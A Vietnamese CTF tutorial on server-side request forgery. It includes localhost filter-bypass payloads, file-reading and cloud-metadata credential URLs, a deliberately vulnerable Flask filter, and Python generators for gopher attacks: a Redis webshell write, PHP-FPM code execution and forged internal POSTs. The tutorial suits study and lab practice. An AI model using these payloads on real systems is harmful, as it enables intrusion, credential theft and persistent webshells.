# SSRF

SSRF (Server-Side Request Forgery) xảy ra khi bạn **bắt được server gửi request thay mình** tới một địa chỉ do bạn chọn. Từ máy bạn thì không với tới được `127.0.0.1` hay mạng nội bộ của server, nhưng chính server thì với tới được. SSRF biến server thành cây cầu dẫn vào bên trong.

Trong CTF, đầu bên kia cây cầu thường là: một trang quản trị chỉ cho phép truy cập từ `127.0.0.1`, một dịch vụ nội bộ không cần mật khẩu (Redis, PHP-FPM, API nội bộ), hoặc tệp trên server qua `file://`.

![Server làm cầu nối vào mạng nội bộ](hinh-anh/ssrf-noi-bo.svg)

> **Môi trường đã chạy thử:** sáu client gửi request là Python `requests` 2.34 và `urllib` (Python 3.12), PHP 8.3 với `curl` (libcurl 8.14) và `file_get_contents`, `curl` dòng lệnh 8.14, Node.js 22 `fetch`. Dịch vụ nội bộ: Redis 6.2 và 8.12, PHP-FPM 8.3. Thêm curl từ 7.68 đến 8.4 cho phần PHP-FPM. Mọi kết quả trong bảng đều đã chạy, chỗ nào chưa thử sẽ ghi rõ. Mục [Lấy flag](#lấy-flag) chạy trên một lab cất flag thật ở tệp, ở một dịch vụ nội bộ và trong Redis.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Client nào đang gửi request?](#client-nào-đang-gửi-request)
- [Vượt bộ lọc địa chỉ nội bộ](#vượt-bộ-lọc-địa-chỉ-nội-bộ)
- [Lợi dụng khác biệt khi phân tích URL](#lợi-dụng-khác-biệt-khi-phân-tích-url)
- [Vượt bằng chuyển hướng](#vượt-bằng-chuyển-hướng)
- [Đọc tệp với file://](#đọc-tệp-với-file)
- [Tấn công dịch vụ nội bộ bằng gopher://](#tấn-công-dịch-vụ-nội-bộ-bằng-gopher)
- [Cloud metadata](#cloud-metadata)
- [Blind SSRF](#blind-ssrf)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một tính năng "xem trước liên kết" viết bằng PHP:

```php
echo file_get_contents($_GET['url']);
```

Trang `/admin` của ứng dụng chỉ cho phép truy cập từ `127.0.0.1`. Bạn gửi:

```text
?url=http://127.0.0.1/admin
```

Server tự gửi request tới chính nó. Với trang `/admin`, request này đến từ `127.0.0.1`, hoàn toàn hợp lệ, và nội dung trang quản trị được in ra cho bạn.

## Dấu hiệu nhận biết

**Tính năng hay dính:** xem trước liên kết, lấy ảnh đại diện từ URL, nhập dữ liệu từ URL, webhook, kiểm tra trang web còn sống, xuất PDF từ HTML, proxy ảnh, đọc RSS.

**Tên tham số đáng ngờ:** `url`, `uri`, `link`, `src`, `href`, `dest`, `target`, `callback`, `webhook`, `feed`, `image_url`, `avatar_url`, `proxy`, `endpoint`, `host`, `server`.

**Thông báo lỗi lộ client:**

| Thông báo | Client |
|---|---|
| `Failed to connect to 10.0.0.5 port 8080 after 0 ms: Could not connect to server` | curl (PHP `curl_exec` hoặc lệnh `curl`) |
| `URL rejected: Malformed input to a URL function` | curl |
| `file_get_contents(...): Failed to open stream: Connection refused` | PHP `file_get_contents` |
| `HTTPConnectionPool(host=..., port=...): Max retries exceeded` | Python `requests` |
| `<urlopen error [Errno 111] Connection refused>` | Python `urllib` |
| `fetch failed` kèm `ECONNREFUSED` | Node.js `fetch` |

## Phát hiện nhanh

1. **Server có gọi ra ngoài không?** Gửi `url=https://ATTACKER/thu` rồi xem máy của bạn có nhận request không. Header `User-Agent` cho biết luôn client (bảng ở mục sau).
2. **Có tới được localhost không?** Gửi `url=http://127.0.0.1/`, rồi so sánh với một cổng chắc chắn đóng như `url=http://127.0.0.1:1/`. Phản hồi khác nhau là có SSRF.
3. **Có đọc được tệp không?** Gửi `url=file:///etc/passwd`.

Có thể tận dụng luôn bảng ở mục sau để biết nên thử gì tiếp: client không hỗ trợ `gopher://` thì đừng tốn thời gian với Redis.

## Client nào đang gửi request?

Mỗi client có khả năng khác nhau, và điều đó quyết định bạn làm được gì. Kết quả thử:

| Client | `User-Agent` mặc định | `file://` | `gopher://`, `dict://` | Theo chuyển hướng HTTP | URL dạng `user@host` |
|---|---|---|---|---|---|
| Python `requests` | `python-requests/2.34.2` | Không | Không | Có | Có |
| Python `urllib` | `Python-urllib/3.12` | **Có** | Không | Có | Báo lỗi |
| PHP `curl_exec` | Không gửi | **Có** | **Có** | Chỉ khi bật `CURLOPT_FOLLOWLOCATION` | Có |
| PHP `file_get_contents` | Không gửi | **Có** | Không | Có | Có |
| Lệnh `curl` | `curl/8.14.1` | **Có** | **Có** | Chỉ khi có `-L` | Có |
| Node.js `fetch` | `node` | Không | Không | Có | Từ chối |

Request đến máy bạn mà **không có `User-Agent`**, nhiều khả năng đó là PHP. Nếu là `curl_exec` thì bạn có `gopher://`, đây là con đường lên RCE.

## Vượt bộ lọc địa chỉ nội bộ

Bộ lọc kiểu danh sách đen thường chỉ so sánh chuỗi với `127.0.0.1` và `localhost`. Các cách viết khác dưới đây **đều tới được localhost với cả sáu client** (đã thử):

| Cách viết | Vì sao chạy |
|---|---|
| `127.1` | Phần còn thiếu được hiểu là số 0: `127.0.0.1` |
| `0`, `0.0.0.0` | Trên Linux, kết nối tới `0.0.0.0` là kết nối tới chính máy đó |
| `2130706433` | `127.0.0.1` viết thành một số thập phân |
| `0x7f000001`, `0x7f.0.0.1` | Viết dạng thập lục phân |
| `0177.0.0.1` | Viết dạng bát phân (số `0` đứng đầu) |
| `[::1]`, `[::]` | Địa chỉ IPv6 của localhost |
| `[::ffff:127.0.0.1]` | Địa chỉ IPv4 đặt trong IPv6 |
| `localtest.me`, `127.0.0.1.nip.io` | Tên miền công khai trỏ về `127.0.0.1` (cần server phân giải được DNS ra Internet) |

Thêm hai cách viết bằng ký tự Unicode, chỉ chạy với **PHP `curl_exec` và Node.js `fetch`** (Python và `file_get_contents` báo lỗi):

```text
http://127。0。0。1/          (dấu chấm kiểu chữ Nhật)
http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/           (chữ cái trong vòng tròn)
```

**Bộ lọc nhìn thấy gì?** `urlparse` của Python và `parse_url` của PHP giữ nguyên chuỗi, ví dụ host vẫn là `2130706433`, nên so sánh chuỗi với `127.0.0.1` là trượt. Riêng `new URL()` của Node.js chuẩn hoá luôn (`2130706433` và `127.1` đều thành `127.0.0.1`, `0` thành `0.0.0.0`), nên với bộ lọc viết bằng Node.js chỉ còn cách dùng tên miền như `localtest.me`.

**Không chỉ có localhost:** đọc `/etc/hosts` (nếu có lỗi đọc tệp) để biết tên các container khác. Trong Docker, các dịch vụ hay có tên dễ đoán như `redis`, `db`, `mysql`, `internal`, `api`, `backend`. Các dải mạng nội bộ là `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`.

## Lợi dụng khác biệt khi phân tích URL

Bộ lọc dùng một hàm để phân tích URL, còn thư viện gửi request lại phân tích theo cách khác. Tìm được URL mà hai bên hiểu khác nhau là vượt được bộ lọc. Kết quả thử với bộ lọc chỉ cho phép `allowed.com`:

| URL | Bộ lọc thấy host là | Request thật sự đi tới |
|---|---|---|
| `http://127.0.0.1:8000\@allowed.com/` | `allowed.com` với `urlparse` (Python) và `parse_url` (PHP) | `127.0.0.1` với `requests` và Node.js `fetch`. PHP `curl_exec` thì đi tới `allowed.com` |
| `http://allowed.com@127.0.0.1:8000/` | `127.0.0.1` ở mọi hàm | `127.0.0.1` |
| `http://allowed.com.127.0.0.1.nip.io:8000/` | `allowed.com.127.0.0.1.nip.io` | `127.0.0.1` |
| `http://127.0.0.1:8000?@allowed.com/`, `http://127.0.0.1:8000#@allowed.com/` | `127.0.0.1` | `127.0.0.1` |
| `http://allowed.com#@127.0.0.1:8000/` | `allowed.com` | `allowed.com`, không vượt được |

Đọc bảng thế nào:

- **Dòng đầu là cặp "Python lọc bằng `urlparse`, gửi bằng `requests`"**, rất hay gặp trong bài Flask. `urlparse` coi `127.0.0.1:8000\` là phần tên đăng nhập, còn `requests` coi `\` là bắt đầu đường dẫn. Muốn chọn đường dẫn, thêm `/../` phía sau: `http://127.0.0.1:8000\@allowed.com/../admin` khiến `requests` và Node.js `fetch` gửi tới đúng `/admin` (đã thử). Viết `%2e%2e` thay cho `..` thì không chạy.
- **Dòng 2 đến dòng 4** chỉ thắng được bộ lọc so sánh chuỗi ngây thơ, kiểu "URL phải bắt đầu bằng `http://allowed.com`" hoặc "URL phải chứa `allowed.com`". Bộ lọc nào phân tích URL rồi so sánh host thì không lừa được.
- **Dòng cuối** là mẹo cũ trên mạng, các thư viện hiện nay đều đã thống nhất cách hiểu.

Mẫu mã dễ dính kiểu dòng đầu:

```python
from urllib.parse import urlparse
import requests


@app.get("/fetch")
def fetch():
    url = request.args["url"]
    if urlparse(url).hostname != "allowed.com":
        abort(403)
    return requests.get(url).text
```

## Vượt bằng chuyển hướng

Bộ lọc chỉ kiểm tra URL bạn gửi. Nếu URL đó trỏ về máy của bạn, và máy của bạn trả về `302` chuyển hướng tới địa chỉ nội bộ, client sẽ ngoan ngoãn đi theo. Dựng một máy chủ chuyển hướng nhỏ:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

DICH = "http://127.0.0.1:8000/admin"      # địa chỉ nội bộ muốn server đi tới


class ChuyenHuong(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header("Location", DICH)
        self.end_headers()


HTTPServer(("0.0.0.0", 8081), ChuyenHuong).serve_forever()
```

Rồi gửi `url=http://ATTACKER:8081/`. Kết quả thử:

- `requests`, `urllib`, `file_get_contents`, Node.js `fetch` và PHP `curl_exec` có bật `CURLOPT_FOLLOWLOCATION` **đều đi theo** tới địa chỉ nội bộ.
- PHP `curl_exec` mặc định và lệnh `curl` không có `-L` thì không đi theo.
- **Chuyển hướng sang `file://` hay `gopher://` bị mọi client từ chối.** PHP `curl_exec` báo `Protocol "gopher" disabled (in redirect)`. Đừng mong dùng chuyển hướng để đổi scheme.

Trang web có sẵn lỗi open redirect (`/redirect?to=...`) cũng dùng được như máy chủ chuyển hướng, lại còn nằm trên chính tên miền được phép.

**DNS rebinding (chưa thử):** khi bộ lọc tự phân giải tên miền rồi kiểm tra IP, hãy dùng một tên miền trả về IP công khai ở lần phân giải đầu (lúc kiểm tra) và `127.0.0.1` ở lần sau (lúc gửi request). Có dịch vụ dựng sẵn như `rbndr.us`, với tên miền dạng `7f000001.c0a80001.rbndr.us` luân phiên trả về hai IP. Kết quả phụ thuộc bộ nhớ đệm DNS nên có thể phải thử vài lần.

## Đọc tệp với file://

Bốn client hỗ trợ `file://` là `urllib`, PHP `curl_exec`, `file_get_contents` và lệnh `curl` (đã thử):

```text
url=file:///etc/passwd
url=file:///proc/self/environ
url=file:///proc/self/cwd/app.py
```

Danh sách tệp đáng đọc có ở [Path Traversal và LFI](../Path-Traversal-LFI/README.md#tệp-nên-đọc). Client dựa trên curl còn **liệt kê được thư mục** bằng `file:///`, xem [Lấy flag](#bước-1-đọc-tệp-và-liệt-kê-thư-mục).

## Tấn công dịch vụ nội bộ bằng gopher://

`gopher://` là vũ khí mạnh nhất của SSRF. Với URL dạng:

```text
gopher://HOST:PORT/_DỮ_LIỆU
```

client mở kết nối TCP tới `HOST:PORT` rồi gửi nguyên văn `DỮ_LIỆU` (sau khi giải mã URL), kèm một dấu xuống dòng ở cuối. Nghĩa là bạn nói chuyện được với **mọi dịch vụ dùng giao thức dạng văn bản**: Redis, HTTP, SMTP, Memcached... Chỉ client dựa trên curl mới hỗ trợ (PHP `curl_exec` và lệnh `curl`).

**Hai điều luôn phải nhớ:**

- **Mã hoá thêm một lần** khi đặt URL gopher vào tham số của ứng dụng, vì ứng dụng giải mã tham số một lần trước khi đưa cho curl. Ví dụ `%0D%0A` phải gửi thành `%250D%250A` (đã thử qua một ứng dụng PHP có lỗi).
- **Kết thúc phiên cho gọn**: thêm lệnh `QUIT` với Redis, header `Connection: close` với HTTP. Thiếu `QUIT`, curl đứng chờ Redis đến hết thời gian (đã thử).

### Redis (cổng 6379)

Thăm dò phiên bản trước, vì cách khai thác phụ thuộc phiên bản:

```text
dict://127.0.0.1:6379/INFO
```

Kết quả có dòng `redis_version:...` (đã thử). Lệnh thử đơn giản bằng gopher:

```text
gopher://127.0.0.1:6379/_SET%20p2h%20hello%0D%0AGET%20p2h%0D%0AQUIT%0D%0A
```

Phản hồi `+OK $5 hello +OK` nghĩa là bạn đã điều khiển được Redis. Liệt kê khoá bằng `KEYS%20*` cũng chạy.

Gửi `http://127.0.0.1:6379/` thì không được: Redis thấy dòng `Host:` hay `POST` liền cắt kết nối và ghi log `Possible SECURITY ATTACK detected` (đã thử). Phải dùng `gopher://` hoặc `dict://`.

**Ghi webshell (chỉ Redis 6 trở xuống):** đổi thư mục lưu dữ liệu của Redis thành thư mục web, đổi tên tệp lưu thành `shell.php`, lưu một khoá chứa mã PHP rồi ra lệnh `SAVE`. Script dưới đây sinh URL gopher theo giao thức RESP của Redis, an toàn với mọi ký tự đặc biệt:

```python
import sys
from urllib.parse import quote

# Các lệnh Redis muốn chạy, mỗi lệnh là một danh sách đối số
lenh = [
    ["CONFIG", "SET", "dir", "/var/www/html"],
    ["CONFIG", "SET", "dbfilename", "shell.php"],
    ["SET", "p2h", "\n\n<?php system($_GET['c']); ?>\n\n"],
    ["SAVE"],
    ["QUIT"],
]
dich = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1:6379"


def resp(doi_so):
    """Đóng gói một lệnh theo giao thức RESP của Redis."""
    b = b"*%d\r\n" % len(doi_so)
    for a in doi_so:
        a = a.encode()
        b += b"$%d\r\n%s\r\n" % (len(a), a)
    return b


du_lieu = b"".join(resp(c) for c in lenh)
print("gopher://%s/_%s" % (dich, quote(du_lieu)))
```

Kết quả thử:

- **Redis 6.2:** cả năm lệnh trả `+OK`, tệp `shell.php` được tạo và chứa mã PHP.
- **Redis 8.12:** `CONFIG SET dir` bị từ chối với lỗi `can't set protected config`. Từ Redis 7, `dir` và `dbfilename` là cấu hình được bảo vệ, cách ghi webshell này coi như hết đất dụng võ.
- Tệp do Redis tạo trong image Docker chính thức có quyền `600`, nên web server chạy bằng user khác sẽ không đọc được. Cách này chỉ ăn khi Redis và web server chạy cùng máy, chung quyền truy cập thư mục web.

Với Redis mới, hãy nghĩ tới **dữ liệu** thay vì RCE: session lưu trong Redis (đổi `guest` thành `admin`), dữ liệu đệm, hàng đợi công việc. Dùng `KEYS *` để xem có gì, rồi `GET` và `SET`.

### PHP-FPM (cổng 9000)

PHP-FPM nhận request theo giao thức FastCGI. Gửi được gói FastCGI tới nó là chạy được PHP: đặt `PHP_VALUE` thành `auto_prepend_file = php://input` và `PHP_ADMIN_VALUE` thành `allow_url_include = On`, khi đó thân request (mã PHP của bạn) chạy trước tệp PHP được gọi. Script sinh URL gopher:

```python
import sys
from urllib.parse import quote

dich = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1:9000"
tep_php = sys.argv[2] if len(sys.argv) > 2 else "/usr/local/lib/php/PEAR.php"   # một tệp .php có thật trên server
ma = b"<?php system('id'); exit; ?>"                                            # mã PHP sẽ chạy


def ban_ghi(loai, noi_dung):
    """Một bản ghi FastCGI: version 1, loại, request id 1, độ dài, không đệm."""
    return bytes([1, loai, 0, 1, len(noi_dung) >> 8, len(noi_dung) & 0xFF, 0, 0]) + noi_dung


def cap(ten, gia_tri):
    """Một cặp tên và giá trị trong bản ghi PARAMS."""
    def do_dai(n):
        return bytes([n]) if n < 128 else (n | 0x80000000).to_bytes(4, "big")
    return do_dai(len(ten)) + do_dai(len(gia_tri)) + ten + gia_tri


tham_so = {
    b"GATEWAY_INTERFACE": b"FastCGI/1.0",
    b"REQUEST_METHOD": b"POST",
    b"SCRIPT_FILENAME": tep_php.encode(),
    b"SERVER_PROTOCOL": b"HTTP/1.1",
    b"CONTENT_TYPE": b"application/x-www-form-urlencoded",
    b"CONTENT_LENGTH": str(len(ma)).encode(),
    b"PHP_VALUE": b"auto_prepend_file = php://input",       # chạy thân request trước tệp PHP
    b"PHP_ADMIN_VALUE": b"allow_url_include = On",           # cho phép include php://input
}
goi = ban_ghi(1, b"\x00\x01\x00\x00\x00\x00\x00\x00")       # BEGIN_REQUEST, vai trò responder
goi += ban_ghi(4, b"".join(cap(k, v) for k, v in tham_so.items())) + ban_ghi(4, b"")
goi += ban_ghi(5, ma) + ban_ghi(5, b"")
print("gopher://%s/_%s" % (dich, quote(goi)))
```

`SCRIPT_FILENAME` phải là một tệp `.php` có thật: `/usr/local/lib/php/PEAR.php` có sẵn trong image Docker chính thức, hoặc dùng chính `index.php` của ứng dụng.

**Bẫy lớn về phiên bản curl.** Gói FastCGI bắt buộc chứa byte null (`%00`), mà curl từ bản 7.71 trở đi từ chối `%00` trong URL gopher với lỗi `URL using bad/illegal format or missing URL`. Kết quả thử với cùng một URL:

| Phiên bản curl | Kết quả |
|---|---|
| 7.68.0, 7.69.1, 7.70.0 | Chạy, ra `uid=33(www-data)` |
| 7.71.1, 7.74.0, 7.76.1, 7.78.0, 7.81.0, 7.88.1, 8.4.0, 8.14.1 | Bị từ chối |

Gửi chính gói đó qua socket thô thì vẫn chạy, nên payload không sai. Vậy kỹ thuật này chỉ còn dùng được khi server có curl cũ (ví dụ Ubuntu 20.04 đi kèm curl 7.68). Gặp lỗi `bad/illegal format` thì chuyển hướng khác. Các payload cho MySQL hay PostgreSQL qua gopher cũng chứa byte null nên chịu chung số phận.

### Dịch vụ HTTP nội bộ cần POST

Nhiều API nội bộ chỉ nhận POST, mà SSRF thường chỉ cho GET. `gopher://` cho phép tự viết cả request HTTP:

```text
gopher://127.0.0.1:8000/_POST%20/admin%20HTTP/1.1%0D%0AHost:%20127.0.0.1%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%209%0D%0AConnection:%20close%0D%0A%0D%0Auser=evil
```

Kết quả thử: dịch vụ nội bộ nhận đúng `POST /admin` với thân `user=evil`. Nhớ tính `Content-Length` bằng độ dài thân request **trước** khi mã hoá URL.

### Các dịch vụ khác (chưa thử)

| Cổng | Dịch vụ | Hướng khai thác |
|---|---|---|
| 11211 | Memcached | Giao thức văn bản: `stats`, `get KHOÁ`, `set KHOÁ ...` qua gopher |
| 9200 | Elasticsearch | API HTTP: `GET /_cat/indices`, `GET /TÊN_INDEX/_search` |
| 2375 | Docker API | API HTTP: liệt kê, tạo container. Có quyền với Docker API gần như là có quyền với cả máy |
| 5984 | CouchDB | API HTTP: `GET /_all_dbs` |
| 8080, 8000, 5000, 3000 | Ứng dụng web nội bộ | Trang quản trị, API không kiểm tra đăng nhập |

## Cloud metadata

Phần này **chưa thử** vì cần máy chủ đám mây thật, nội dung theo tài liệu của các nhà cung cấp và PayloadsAllTheThings. Bài CTF chạy trên đám mây đôi khi để lộ khoá truy cập qua dịch vụ metadata:

| Nhà cung cấp | URL | Header bắt buộc |
|---|---|---|
| AWS (IMDSv1) | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | Không |
| AWS (IMDSv2) | Lấy token bằng `PUT http://169.254.169.254/latest/api/token` kèm `X-aws-ec2-metadata-token-ttl-seconds: 21600`, rồi gửi kèm `X-aws-ec2-metadata-token` | Cần PUT, SSRF thường không làm được |
| Google Cloud | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` |
| DigitalOcean | `http://169.254.169.254/metadata/v1.json` | Không |
| Alibaba Cloud | `http://100.100.100.200/latest/meta-data/` | Không |

SSRF chỉ gửi được GET trơn thì chỉ AWS IMDSv1, DigitalOcean và Alibaba Cloud là dùng được. Client có `gopher://` thì tự viết request HTTP kèm header như mục trên.

## Blind SSRF

Server gửi request nhưng không trả lại nội dung cho bạn:

- **Xác nhận** bằng một địa chỉ bạn theo dõi được: Burp Collaborator, webhook.site, interactsh. Nhận được request (hoặc ít nhất một truy vấn DNS) là có SSRF.
- **Dò cổng nội bộ bằng tay:** so sánh thời gian phản hồi và thông báo lỗi giữa vài cổng hay gặp (22, 80, 3306, 5432, 6379, 8080, 9000). Đừng quét hàng loạt, vừa chậm vừa gây tải cho server.
- **Khai thác không cần xem phản hồi:** ghi dữ liệu vào Redis, gửi POST tới API nội bộ bằng gopher. Mọi thứ ở mục gopher vẫn chạy dù bạn không thấy kết quả, chỉ cần kiểm tra tác dụng ở nơi khác.

## Khi không thấy kết quả

- **Server chỉ nhận phản hồi là ảnh:** request vẫn được gửi, nên các khai thác "một chiều" vẫn dùng được. Nếu ảnh được lưu lại, tải tệp đã lưu về xem, có khi nội dung nằm nguyên trong đó.
- **Request treo đến hết thời gian:** dịch vụ đích không tự đóng kết nối. Thêm `QUIT` (Redis) hay `Connection: close` (HTTP).
- **Payload gopher không chạy qua ứng dụng nhưng chạy khi gửi thẳng bằng curl:** quên mã hoá thêm một lần. Dấu hiệu khi thử: ứng dụng dùng curl báo `URL rejected: Malformed input to a URL function`, vì `%0D%0A` đã bị giải mã thành ký tự xuống dòng thật trước khi tới curl.
- **`nip.io` không chạy:** server không phân giải được DNS ra Internet, hoặc bộ lọc tự phân giải rồi chặn IP. Dùng cách viết số (`2130706433`, `0x7f000001`) hoặc chuyển hướng.
- **Client chỉ hỗ trợ http và https** (`requests`, Node.js `fetch`): bỏ qua `file://` và `gopher://`, tập trung vào trang web nội bộ và chuyển hướng.

## Lấy flag

Bắt được server gọi `http://127.0.0.1/` mới là mở được cửa. Mục này đi tiếp tới flag theo bốn bước: đọc tệp, tìm dịch vụ nội bộ, vào trang và API nội bộ, rồi lấy dữ liệu trong Redis. Mọi dòng đã chạy qua một trang PHP 8.3 đưa thẳng URL của bạn cho `curl_exec` (libcurl 8.14). Trong máy có một dịch vụ PHP chỉ nghe ở `127.0.0.1:8080` (một trang flag và một API chỉ nhận POST), bên cạnh là một container Redis 6.2 cất flag trong khoá `flag`.

### Bước 1: đọc tệp và liệt kê thư mục

```text
url=file:///flag.txt
url=file:///
url=file:///proc/self/mountinfo
```

Với client dựa trên curl, `file:///` trỏ vào một **thư mục** sẽ trả về danh sách tệp trong đó, mỗi tên một dòng. Kết quả thử: `sbin tmp etc ... flag_mount_51d3.txt start.sh internal flag.txt flag_7c1e9a2b.txt`, lộ ngay cả tệp flag tên ngẫu nhiên. Client khác thì không được như vậy:

| Client | Trỏ `file:///` vào thư mục `/` |
|---|---|
| PHP `curl_exec`, lệnh `curl` | **Trả về danh sách tệp** |
| Java `new URL("file:///")` | **Trả về danh sách tệp** |
| PHP `file_get_contents` | Thất bại |
| Python `urllib` | Lỗi `Is a directory` |

Biến môi trường thì đọc `file:///proc/self/environ` (dưới Apache bị `Permission denied`, lý do ở [trang LFI](../Path-Traversal-LFI/README.md#tệp-nên-đọc)).

### Bước 2: tìm dịch vụ nội bộ

| Đọc | Biết được gì | Kết quả thử |
|---|---|---|
| `file:///proc/net/tcp` | Các cổng đang nghe trên chính máy này (cột `st` bằng `0A`) | `0100007F:1F90`, tức `127.0.0.1:8080`. Cách đổi hex sang địa chỉ ở [trang LFI](../Path-Traversal-LFI/README.md#bước-2-tìm-tên-tệp-khi-không-liệt-kê-được-thư-mục) |
| `file:///etc/hosts` | IP của chính máy, từ đó biết dải mạng nội bộ | `172.24.0.6` |
| `file:///proc/net/arp` | IP các máy cùng mạng vừa liên lạc với máy này | Ba địa chỉ `172.24.0.x` |
| `file:///start.sh` và các script khởi động | Dịch vụ phụ chạy kèm | Lộ lệnh `php -S 127.0.0.1:8080 -t /internal` |

Docker Compose cho các container gọi nhau bằng **tên dịch vụ**, nên cứ đoán thẳng những tên quen: `redis`, `db`, `mysql`, `postgres`, `mongo`, `api`, `backend`, `internal`, `admin`. Trên lab, `dict://redis:6379/INFO` trả về `redis_version:6.2.24` ngay lần đầu.

### Bước 3: trang và API nội bộ

```text
url=http://127.0.0.1:8080/
url=http://127.0.0.1:8080/flag.php
url=http://127.0.0.1:8080/api.php
```

Kết quả thử: trang chủ ghi `Trang quan tri noi bo: /flag.php, /api.php`, trang thứ hai trả flag, còn API trả `Chi nhan POST`. Các đường dẫn nội bộ hay gặp khác: `/admin`, `/flag`, `/internal`, `/debug`, `/actuator/env` (Spring Boot), `/server-status` (Apache).

Dịch vụ chạy chung máy thì đọc luôn mã nguồn của nó để biết API cần gì: `file:///internal/api.php` cho thấy nó đọc thân request dạng JSON và chỉ trả flag khi có `{"hanh_dong":"lay_flag"}`.

SSRF thường chỉ gửi được GET, nên POST phải tự viết bằng `gopher://`. Script dưới đây ghép request HTTP hoàn chỉnh, tự tính `Content-Length` theo byte, rồi in ra cả bản mã hoá thêm một lớp để dán vào tham số:

```python
import sys
from urllib.parse import quote

MAY = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1:8080"          # máy:cổng nội bộ
DUONG_DAN = sys.argv[2] if len(sys.argv) > 2 else "/api.php"
THAN = sys.argv[3] if len(sys.argv) > 3 else '{"hanh_dong":"lay_flag"}'
KIEU = sys.argv[4] if len(sys.argv) > 4 else "application/json"     # hoặc application/x-www-form-urlencoded

yeu_cau = (
    f"POST {DUONG_DAN} HTTP/1.1\r\n"
    f"Host: {MAY}\r\n"
    f"Content-Type: {KIEU}\r\n"
    f"Content-Length: {len(THAN.encode())}\r\n"
    "Connection: close\r\n"
    "\r\n"
    f"{THAN}"
)
gopher = f"gopher://{MAY}/_" + quote(yeu_cau, safe="")
print("URL gopher (mã hoá một lớp):")
print(gopher)
print()
print("Dán vào tham số GET của trang bị SSRF (mã hoá thêm một lớp nữa):")
print(quote(gopher, safe=""))
```

Chạy: `python gopher_post.py 127.0.0.1:8080 /api.php '{"hanh_dong":"lay_flag"}' application/json`, rồi dán dòng cuối vào sau `?url=`. Kết quả thử: trang trả về nguyên phản hồi của API, gồm cả các dòng header và `FLAG{...}` ở cuối. Gửi thân dạng form (`hanh_dong=lay_flag`) thì API trả `Thieu hanh_dong`, vì nó chỉ đọc JSON: đọc mã nguồn hoặc thông báo lỗi để chọn đúng `Content-Type`.

### Bước 4: flag nằm trong Redis

```text
url=dict://redis:6379/GET:flag
url=gopher://redis:6379/_KEYS%20*%0D%0AGET%20flag%0D%0AQUIT%0D%0A
```

Kết quả thử:

- Dòng `dict://` in một dòng lỗi `-ERR Unknown subcommand ... 'libcurl'` trước (curl tự gửi thêm một lệnh chào), rồi mới đến `$20` và flag. Cứ mặc kệ dòng lỗi.
- Dòng `gopher://` liệt kê mọi khoá (`session:9f3a`, `flag`) rồi in giá trị của `flag`. Chưa biết tên khoá thì chạy `KEYS *` trước, như dòng này.

Gửi qua tham số của ứng dụng thì nhớ [mã hoá thêm một lần](#tấn-công-dịch-vụ-nội-bộ-bằng-gopher): `%20` thành `%2520`, `%0D%0A` thành `%250D%250A`. Lệnh `curl --data-urlencode "url=gopher://..."` tự làm việc này.

### Khi vẫn chưa thấy flag

Lên RCE bằng cách ghi webshell qua [Redis 6](#redis-cổng-6379) hoặc [PHP-FPM](#php-fpm-cổng-9000) khi server có curl cũ, rồi tìm flag theo [Tìm và lấy flag](../00-Phuong-Phap/09-Tim-Va-Lay-Flag.md).

## Luyện tập

- [PortSwigger Web Security Academy: SSRF](https://portswigger.net/web-security/ssrf) (7 lab: localhost, hệ thống nội bộ khác, vượt danh sách đen, vượt danh sách trắng, vượt bằng open redirect, blind SSRF qua out-of-band, blind SSRF kèm Shellshock).
- TryHackMe: phòng "SSRF".

## Tham khảo

- [PayloadsAllTheThings: Server Side Request Forgery](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
- [PortSwigger: Server-side request forgery](https://portswigger.net/web-security/ssrf)
- [HackTricks: SSRF](https://hacktricks.wiki/en/pentesting-web/ssrf-server-side-request-forgery/index.html)
- [Orange Tsai: A New Era of SSRF (Black Hat USA 2017)](https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser-In-Trending-Programming-Languages.pdf)
